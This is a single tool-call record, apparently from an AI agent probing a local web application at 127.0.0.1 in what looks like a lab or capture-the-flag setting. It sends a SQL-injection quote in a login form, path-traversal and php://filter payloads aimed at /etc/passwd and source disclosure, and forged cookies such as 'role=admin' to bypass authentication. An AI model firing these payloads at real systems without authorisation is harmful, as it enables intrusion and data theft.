# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_quote_probe","params":{"form":{"password":"x","username":"admin'"},"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/login.php"},"reason":"单引号触发潜在SQL报错","tool_name":"do_http_request"},{"identifier":"index_param_probe","params":{"fuzztag":true,"max-body-size":500,"max-requests":7,"timeout":10,"url":"http://127.0.0.1:33003/index.php{{params(q)}}","variables":{"q":["?page=about","?page=about.php","?page=../../../../etc/passwd","?id=1'","?id=1","?file=about.php","?page=php://filter/convert.base64-encode/resource=index"]}},"reason":"探测 index.php 参数是否存在文件包含/SQL注入","tool_name":"do_http_request"},{"identifier":"home_bypass_probe","params":{"fuzztag":true,"headers":{"Cookie":"{{params(c)}}"},"max-body-size":400,"max-requests":5,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33003/home.php","variables":{"c":["PHPSESSID=1","admin=1","loggedin=1","user=admin","role=admin"]}},"reason":"探测 home.php 认证绕过","tool_name":"do_http_request"}],"identifier":"probe_params_auth"}
```

